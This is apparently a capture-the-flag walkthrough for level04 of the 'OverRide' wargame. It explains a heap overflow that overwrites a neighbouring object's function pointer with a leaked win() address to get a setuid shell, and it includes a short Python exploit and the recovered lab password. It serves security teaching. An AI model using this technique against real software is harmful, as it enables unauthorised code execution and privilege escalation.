# OverRide - level04 (marly) Walkthrough

> 64-bit **linear heap overflow** — overflow one chunk's buffer into the *next* chunk's
> function pointer and point it at the planted `win()`.
> **Result (level05 password): `nq4hvqtyfsd4khbjshrc2e47pzdz00uq`**

level03 corrupted the allocator's free-list (tcache poisoning). level04 is simpler and more
direct: the object itself carries a **function pointer**, and a plain overflow reaches the
*neighbouring* object's pointer. No tcache tricks, no leak beyond the one the program prints.

---

## 0. Goal

`marly` is setuid `flag04`; `main()` runs `setreuid(geteuid(), geteuid())`, so a shell we spawn is
`flag04` and can read the next password:

```
$ cat /home/flag04/.pass
nq4hvqtyfsd4khbjshrc2e47pzdz00uq
```

And again a gift:

```c
static void win(void) { system("/bin/sh"); }
...
printf("[MARLY] curator @ %p\n", (void *)win);   // win()'s runtime address, printed for us
```

We don't even need the code base — we overwrite a pointer with the leaked `win` address directly.

---

## 1. Recon

### 1-1. Protections

```
PIE: enabled   Canary: yes   NX: yes   RELRO: Full   SHSTK/IBT: enabled (CET)
```

None of these stop us: there is **no stack overflow** (canary/RELRO irrelevant), and the hijack is
a **forward-edge indirect call** (not a `ret`), so the shadow stack never sees it. The only CET
rule that applies is **IBT**: the indirect-call target must start with `endbr64`. `win()` does
(every function does), so IBT is satisfied — which is exactly why the level hands us a `win`.

### 1-2. The object (`marly.c`)

```c
typedef struct piece_s {
    void (*render)(struct piece_s *);   // offset 0  <-- the target
    char title[40];                     // offset 8
} piece_t;                              // sizeof == 48 -> malloc'd as a 0x40 chunk

static piece_t *gallery[16];
```

Menu:

```c
acquire(i)     : gallery[i] = malloc(48); gallery[i]->render = show_title; title = zeros
annotate(i)    : read(fd, gallery[i]->title, n);   // ★ 'n' attacker-chosen, size ignored
display(i)     : gallery[i]->render(gallery[i]);    // indirect call through the pointer
deaccession(i) : free(gallery[i]); gallery[i]=NULL; // clean (no UAF here)
```

### 1-3. The bug

`annotate()` reads an attacker-controlled `n` bytes into a 40-byte field → **heap overflow**.
`title` lives *after* our own `render`, so we can't smash our own pointer by writing forward — but
we **can** run off the end of the chunk and into the next one.

---

## 2. The idea in one picture

Allocate two pieces back-to-back (A in slot 0, B in slot 1). Fresh same-size `malloc`s are
contiguous, so B sits `0x40` bytes after A:

```
          A_chunk                         B_chunk = A_chunk + 0x40
          |                               |
 +--------+--------+----------------------+--------+--------+----------------------+
 |prev|size| A.render | A.title[40] ...    |prev|size| B.render | B.title[40] ...  |
 +--------+--------+----------------------+--------+--------+----------------------+
 A+0x00   A+0x08   A+0x10     A+0x18                A+0x40   A+0x48   A+0x50
                              ^ write starts here                     ^ we want to land here
                              |------------- 0x38 (56) bytes ---------|
```

- `A.title` starts at `A_chunk + 0x18`.
- `B.render` is at `B_chunk + 0x10 = A_chunk + 0x50`.
- Distance = `0x50 - 0x18 = 0x38 = 56` bytes.

So **`56 bytes of filler + p64(win)`** written through `A.title` lands `win` exactly on
`B.render`. (The filler also scribbles over B's chunk header, which is harmless because we never
free B.) Then `display(1)` calls `B.render(B)` == `win()` → shell.

---

## 3. The exploit

```python
win = leak_from("curator @ ")       # printed win() address -> used verbatim

acquire(0)                          # chunk A
acquire(1)                          # chunk B  (== A + 0x40)
annotate(0, b'A'*0x38 + p64(win))   # overflow A.title -> B.render = win
display(1)                          # B.render(B) -> win() -> system("/bin/sh")
```

That is the whole exploit — no base arithmetic, no tcache, no second leak.

---

## 4. Scripting gotcha (same as level03)

After sending the slot number for `display`, `rd_long()` reads with `read(fd, buf, 31)` and a
single `read` can grab `"1\n"` plus the start of whatever you send next. Sending the shell command
too fast therefore truncates it. A short `sleep` after triggering `display` (before feeding the
shell) avoids it.

---

## 5. Result

```
$ python3 exploit.py
[+] win() = 0x5b2392d2b2c9
uid=1016(flag04) gid=1007(level04) groups=1007(level04),1001(levelgroup)
FLAG04:
nq4hvqtyfsd4khbjshrc2e47pzdz00uq
```

**level05 password: `nq4hvqtyfsd4khbjshrc2e47pzdz00uq`**  (verified: logs in as `level05`).

---

## 6. One-line summary (for review)

```
heap overflow (annotate ignores the 40-byte title size)
  └─ two adjacent 0x40 chunks A, B
      └─ write 0x38 filler + win through A.title  -> overwrite B.render with win
          └─ display(B) -> B.render(B) == win() -> system("/bin/sh")
              └─ setreuid in main() => shell is flag04 => read /home/flag04/.pass
```

**Takeaways**
- A function pointer *inside* a heap object is a prime overflow target — but mind the field order:
  here `title` is after `render`, so you reach the **next** object's pointer, not your own.
- Same-size fresh allocations are contiguous (`0x40` apart for a 48-byte object), so the overflow
  distance is deterministic.
- CET/IBT is satisfied by calling a real function (`win`, which has `endbr64`); the shadow stack
  is irrelevant because this is a forward-edge call, not a return.
- When the program prints a code pointer, PIE buys the defender nothing.
